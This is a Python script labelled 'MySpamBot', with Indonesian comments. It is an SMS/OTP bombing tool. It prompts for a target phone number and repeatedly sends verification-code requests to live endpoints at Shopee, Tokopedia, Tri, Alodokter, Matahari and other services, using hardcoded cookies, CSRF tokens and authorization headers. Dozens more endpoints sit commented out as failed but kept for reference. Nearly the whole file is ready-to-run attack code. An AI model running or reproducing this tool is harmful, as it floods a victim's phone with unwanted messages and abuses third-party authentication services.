import sys
import subprocess
import time
import random
import os
import json
import re

try:
    import requests
except ImportError:
    subprocess.check_call([sys.executable, "-m", "pip", "install", 'requests'])
    import requests

# Warna Terminal
hijau   = "\033[1;92m"
putih   = "\033[1;97m"
merah   = "\033[1;91m"
kuning  = "\033[1;93m"

def clear_screen():
    os.system('cls' if os.name == 'nt' else 'clear')

def countdown(time_sec):
    while time_sec > 0:
        mins, secs = divmod(time_sec, 60)
        print(f"{kuning}[*] Menunggu siklus berikutnya {mins:02d}:{secs:02d}...", end='\r')
        time.sleep(1)
        time_sec -= 1
    print(" " * 60, end='\r')

# FUNGSI PEMBANTU: Menampilkan log + isi pesan asli dari server
def req(method, name, url, show_log=False, **kwargs):
    try:
        res = requests.request(method, url, timeout=5, **kwargs)
        
        # Bersihkan teks dari enter dan spasi berlebih
        resp_text = res.text.replace("\n", " ").replace("\r", " ").strip()
        
        # Potong teks jika terlalu panjang agar tidak memenuhi terminal
        snippet = (resp_text[:120] + "...") if len(resp_text) > 120 else resp_text
        
        if res.status_code in (200, 201, 202):
            if show_log:
                print(f"{hijau}[OK] {name}{putih} - {snippet}")
            else:
                print(f"{hijau}[OK] {name}{putih} - Request diterima")
        else:
            if show_log:
                print(f"{kuning}[GAGAL] {name}{putih} - HTTP {res.status_code}: {snippet}")
            else:
                print(f"{kuning}[GAGAL] {name}{putih} - Ditolak server (HTTP {res.status_code})")
                
    except requests.exceptions.Timeout:
        print(f"{merah}[TIMEOUT] {name}{putih} - Server terlalu lama merespons")
    except requests.exceptions.ConnectionError:
        print(f"{merah}[MATI] {name}{putih} - Domain tidak ditemukan / diblokir")
    except Exception as e:
        print(f"{merah}[ERROR] {name}{putih} - {type(e).__name__}")

def jam(nomor, show_log): 
    print("Program Berjalan!")
    b = nomor[1:12]
    c = "62" + b
    
    for siklus in range(10):
        print(f"\n{putih}=== Memulai Siklus Ke-{siklus} ===")
        
        # ==========================================
        # --- API YANG MASIH BERFUNGSI (OK) ---
        # ==========================================
        req("POST", "Thai_friendly", "https://www.thaifriendly.com/pl/index.php", show_log=show_log, headers={'user-agent':'Mozilla/5.0'}, data={'z':'phonelogingetpin','country':'62','number':b,'ppclienttoken':'igq39qdc9rwk2ax1zrgdq'})
        
        shopee_cookies = "REC_T_ID=e7bfd49e-b230-11ec-bdcc-2cea7f46f39f; csrftoken=I8eSRy1l27NAL6ES8c9l05vVmpJMp8wd;"
        req("POST", "Shopee", "https://shopee.co.id/api/v4/otp/send_vcode", show_log=show_log, data={"phone":c,"force_channel":"true","operation":7,"channel":2,"supported_channels":[1,2,3]}, headers={"User-Agent": "Mozilla/5.0", "x-csrftoken": "I8eSRy1l27NAL6ES8c9l05vVmpJMp8wd", "cookie": shopee_cookies})
        
        req("POST", "RupiahCepat", "https://apiservice.rupiahcepatweb.com/webapi/v1/request_login_register_auth_code", show_log=show_log, headers={"accept": "application/json", "content-type": "application/x-www-form-urlencoded; charset=UTF-8"}, data={"data":json.dumps({"mobile":nomor,"noise":"1583590641573155574","request_time":"158359064157312","access_token":"11111"})})
        
        req("POST", "Klikwa", "https://api.klikwa.net/v1/number/sendotp", show_log=show_log, headers={'Authorization':'Basic QjMzOkZSMzM='}, data=json.dumps({"number":"+62"+b}))
        
        req("POST", "Tri", "https://registrasi.tri.co.id/daftar/generateOTP?", show_log=show_log, data={'msisdn':nomor})
        
        req("POST", "Matahari", "https://www.matahari.com/rest/V1/thorCustomers/registration-resend-otp", show_log=show_log, data=json.dumps({"otp_request":{"mobile_number":nomor,"mobile_country_code":"+62"}}))
        
        req("POST", "Omamori", "https://omamoriexpress.isellershop.com/services/identity/requestOTP", show_log=show_log, data={'destination':'0'+b,'otpLength':'6'})
        
        req("GET", "Pinjamindo", f"https://appapi.pinjamindo.co.id/api/v1/custom/send_verify_code?mobile=62{b}&af_id=1603255661130-6766273395770306663&app=pinjamindo&b=vivo&c=GooglePlay&gaid=bce68810-4f8a-4675-9452-e0d8565c9a50&instance_id=eEARw8yXQImtIANt3oU0zh&is_root=0&l=in&m=vivo+1902&os=android&r=9&sdk=28&simulator=0&t=1432349188&v=10011&sign=46565D573B5BB08099A60A3414F265550092E215", show_log=show_log)
        
        req("POST", "Harnic", "https://harnic.id:443/login/phone_auth_OTP", show_log=show_log, data={'phone':nomor})
        
        req("POST", "Alodokter", "https://www.alodokter.com/login-with-phone-number", show_log=show_log, data=json.dumps({"user": {"phone": "+62"+nomor}}))
        
        # (Opsional) Tokopedia agak rawan gagal karena butuh token
        try:
            r = requests.get(f'https://accounts.tokopedia.com/otp/c/page?otp_type=116&msisdn={nomor}', headers={'User-Agent': "Mozilla/5.0"}, timeout=5)
            tk = re.search(r'\<input\ id=\"Token\"\ value=\"(.*?)\"\ type\=\"hidden\"\>', r.text)
            if tk:
                req("POST", "Tokopedia", 'https://accounts.tokopedia.com/otp/c/ajax/request-wa', show_log=show_log, headers={'User-Agent': "Mozilla/5.0",'Content-Type' : 'application/x-www-form-urlencoded; charset=UTF-8'}, data={"otp_type" : "116","msisdn" : nomor,"tk" : tk.group(1),"email" : '',"original_param" : "","user_id" : "","signature" : "","number_otp_digit" : "6"})
        except Exception: pass


        # ==========================================
        # --- API MATI / GAGAL (Disimpan untuk referensi) ---
        # ==========================================
        # req("POST", "Klikdoc", "https://nuubi.herokuapp.com/api/spam/klikdok", data={'number':nomor})
        # req("GET", "Ktbs", f"https://core.ktbs.io/v2/user/registration/otp/{nomor}")
        # req("POST", "Trimegah", "https://sbn.trimegah.id/agent/register/sendOtp", data={ 'noHp':nomor,'email':'yvtix@zx.id' })
        # req("POST", "Rupa-rupa", "https://wapi.ruparupa.com/auth/generate-otp", headers={"authorization":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1dWlkIjoiYTQyNDMyZDctZjI5NS00Zjk0LTllYTYtZjlkZmM0ZDgwY2RiIiwiaWF0IjoxNjU3MTI0OTQwLCJpc3MiOiJ3YXBpLnJ1cGFydXBhIn0.4j37JW_U6DVynJ0wCxHmVNI8SbpsaeUgqk3SEihJmvs"}, data=json.dumps({"phone":"0"+nomor,"action":"register","channel":"message","email":"","token":"","customer_id":"0","is_resend":0}))
        # req("POST", "Payfazz", "https://api.payfazz.com/v2/phoneVerifications", data={"phone":"0"+nomor})
        # req("GET", "Redbus", f"https://m.redbus.id/api/getOtp?number={nomor}&cc=62&whatsAppOpted=True")
        # req("POST", "DuniaGames", "https://api.duniagames.co.id/api/transaction/v1/top-up/transaction/req-otp/", json={"phoneNumber":("0"+b),"inquiryId":"219424679"})
        # req("POST", "Alodoc", "https://nuubi.herokuapp.com/api/spam/alodok"h, data={"number":nomor})
        # req("POST", "Justdial", f"https://t.justdial.com/api/india_api_write/10aug2016/sendvcode.php?mobile={nomor}")
        # req("POST", "ConfirmTkt", f"https://securedapi.confirmtkt.com/api/platform/register?mobileNumber={nomor}")
        # req("POST", "MPL", "https://global-api.mpl.live/auth/init/otp", data='{"countryCode":62,"mobileNumber":"' + b + '","referrerCode":"","signUpOfferCode":"","imei":{"imei1":"","imei2":""},"gameId":1000002,"ivbb":"","userUid":"a0861be9-9c71-44ae-b9a2-6a63b8edba48"}')
        # req("POST", "Bocil", "https://bocil.id/mobile/v1/miscallotp_request.php", data={'user_id':'','language':'in','phone':'62'+b,'device_id':'590bc36d99d6dddb','retry':'0'})
        # req("POST", "Battlefront", "https://battlefront.danacepat.com/v1/auth/common/phone/send-code", data={'mobile_no':b})
        # req("POST", "Danafix", "https://api.danafix.id/mob/client/verification/send", data='{"client_id":"0%s","guid":"dcd0b4e8-c9f7-4fe2-b66b-5e022a14acb8","type":"new","otp_via_zalo":false}'%b)
        # req("POST", "Jumpstart", "https://api.jumpstart.id/graphql", data=json.dumps({"operationName":"CheckPhoneNoAndGenerateOtpIfNotExist","variables":{"phoneNo":"+62"+b},"query":"query CheckPhoneNoAndGenerateOtpIfNotExist($phoneNo: String!) { checkPhoneNoAndGenerateOtpIfNotExist(phoneNo: $phoneNo) }"}))
        # req("POST", "Asani", "https://api.asani.co.id/api/v1/send-otp", data=json.dumps({"phone":"62"+b,"email":"akuntesnuyul@gmail.com"}))
        # req("POST", "Nutriclub", f"https://www.nutriclub.co.id/otp/?phone=0{b}&old_phone=0{b}")
        # req("PUT", "Depop", "https://webapi.depop.com/api/auth/v1/verify/phone", data=json.dumps({"phone_number":nomor,"country_code":"ID"}))
        # req("POST", "Sooplai", "https://api.sooplai.com/customer/register/otp/request", data=json.dumps({"phone":nomor}))
        # req("GET", "Jagreward", f"https://id.jagreward.com/member/verify-mobile/{b}/")
        # req("POST", "Sampingan", "https://srv3.sampingan.co.id/auth/generate-otp", data=json.dumps({"countryCode":"+62","phoneNumber":b}))
        # req("GET", "Indomaret", f"https://account-api-v1.klikindomaret.com/api/PreRegistration/SendOTPSMS?NoHP={nomor}")
        # req("POST", "Qtva", "https://qtva.id/page/frames.php?f=eVBDUVU0NE1DTStQTmgvallDaTA0QT09&p=RUtYZFBydUdXTmVWMUtnc3M1ZmtnVFpMSXRxTWlvQUduaTR6VFZzRk00UT0=&hc=bmFSencyM2FmUWxmckV4Y0pXdEVOQ1pYZW5pY0pXSlBENHZSaCtJNmtTSnR0SHJWeEJaOUhWZHVSUHpRcXhWTg==", data={"namaDepan":"Tahalu"+str(random.randrange(11,99)),"emailNomor":"random@mail.com","password":"Indo"+str(random.randrange(111,999)),"konfirmasiPass":"Indo"+str(random.randrange(111,999))})
        # req("POST", "Jamtangan", "https://apiv2.jamtangan.com/validateuniqueid", files={'params':(None, nomor),'step':(None, '2'),'type':(None, 'sms')})
        # req("POST", "Tokomanamana", "https://tokomanamana.com/ma/auth/request_token_merchant/", data={'phone':nomor})
        # req("POST", "Sayurbox", "https://www.sayurbox.com/graphql/v1?deduplicate=1", data=json.dumps({"operationName":"generateOTP","variables":{"destinationType":"whatsapp","identity":"+62"+nomor},"query":"mutation generateOTP($destinationType: String!, $identity: String!) { generateOTP(destinationType: $destinationType, identity: $identity) { id } }"}))
        # req("POST", "Tokko", "https://api.tokko.io/graphql", data=json.dumps({"operationName":"generateOTP","variables":{"generateOtpInput":{"phoneNumber":"+62"+nomor,"hashCode":"","channel":"WHATSAPP","userType":"MERCHANT"}},"query":"mutation generateOTP($generateOtpInput: GenerateOtpInput!) { generateOtp(generateOtpInput: $generateOtpInput) { phoneNumber } }"}))
        # req("POST", "Carsome", "https://www.carsome.id/website/login/sendSMS", data=json.dumps({"username":nomor,"optType":1}))
        # req("POST", "Jenius", "https://api.btpn.com/jenius", data=json.dumps({"query": "mutation registerPhone($phone: String!,$language: Language!) { registerPhone(input: {phone: $phone,language: $language}) { authId tokenId } }","variables": {"phone":"+62"+nomor,"language": "id"}}))
        # req("POST", "Pizzahut", "https://api-prod.pizzahut.co.id/customer/v1/customer/register", data=json.dumps({"email": "aldigg088@gmail.com","first_name": "Xenzi","last_name": "Wokwokw","password": "Aldi++\\/67","phone": "0"+nomor,"birthday": "2000-01-02"}))
        # req("POST", "Kredinesia", "https://api.kredinesia.id/v1/login/verificationCode", data=json.dumps({"phone":nomor,"captcha":""}))
        # req("POST", "Ginee", "https://accounts.ginee.com/api/iam-service/account/send-verification-code", data=json.dumps({"account":"0"+nomor,"countryCode":"ID","verificationPurpose":"USER_REGISTRATION","verificationType":"PHONE"}))
        # req("POST", "Misteraladin", "https://m.misteraladin.com/api/members/v2/otp/request", data=json.dumps({"phone_number_country_code":"62","phone_number":nomor,"type":"register"}))
        
        # --- API Alternatif (Herokuapp / Grab) ---
        # req("POST", "Grabtaxi", "https://p.grabtaxi.com/api/passenger/v2/profiles/register", data={'phoneNumber':nomor, 'countryCode': 'ID', 'name': 'nuubi', 'email': 'nuubi@mail.com', 'deviceToken': '*'})
        # req("POST", "Grab", "https://api.grab.com/grabid/v1/phone/otp", data={'method':'CALL','countryCode':'id','phoneNumber':nomor,'templateID':'pax_android_production'})
        # req("POST", "Grabfood", f"https://api-sms-v2.herokuapp.com/grab-food?phone={nomor}")
        # req("POST", "Nhaphang", f"https://api-sms-v2.herokuapp.com/nhap-hang-247?phone={nomor}")
        # req("POST", "Elines", f"https://api-sms-v2.herokuapp.com/elines?phone={nomor}")
        # req("POST", "Metavn", f"https://api-sms-v2.herokuapp.com/meta-vn?phone={nomor}")
        # req("POST", "Bachhoaxanh", f"https://api-sms-v2.herokuapp.com/bach-hoa-xanh?phone={nomor}")
        # req("POST", "Tiki", f"https://api-sms-v2.herokuapp.com/tiki?phone={nomor}")
        # req("POST", "Gojoy", f"https://api-sms-v2.herokuapp.com/gojoy?phone={nomor}")
        # req("POST", "Vntrip", f"https://api-sms-v2.herokuapp.com/vntrip?phone={nomor}")
        # req("POST", "Thegioididong", f"https://api-sms-v2.herokuapp.com/the-gioi-di-dong?phone={nomor}")

        print(f"\n{hijau}[+] Siklus Spam Ke-{siklus} Selesai.{putih}")
        countdown(120)

def main():
    clear_screen()
    print(f"\n{putih}=== MySpamBot ===")
    nomor = input(f"{putih}Masukkan Nomor Target (08xxx): {hijau}")
    if nomor.startswith("0"):
        nomor = nomor[1:] 
    
    # Pilihan menampilkan log
    while True:
        log_choice = input(f"{putih}Tampilkan log detail respons dari server? (y/t): {hijau}").lower()
        if log_choice == 'y':
            show_log = True
            break
        elif log_choice == 't':
            show_log = False
            break
        else:
            print("Pilihan tidak valid. Masukkan 'y' atau 't'.")

    print(f"{putih}Infinite Loop Spam ke {merah}{nomor} {putih}is Ready!")
    jam(nomor, show_log)

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n\n{merah}[!] Program dihentikan oleh pengguna.")
        sys.exit()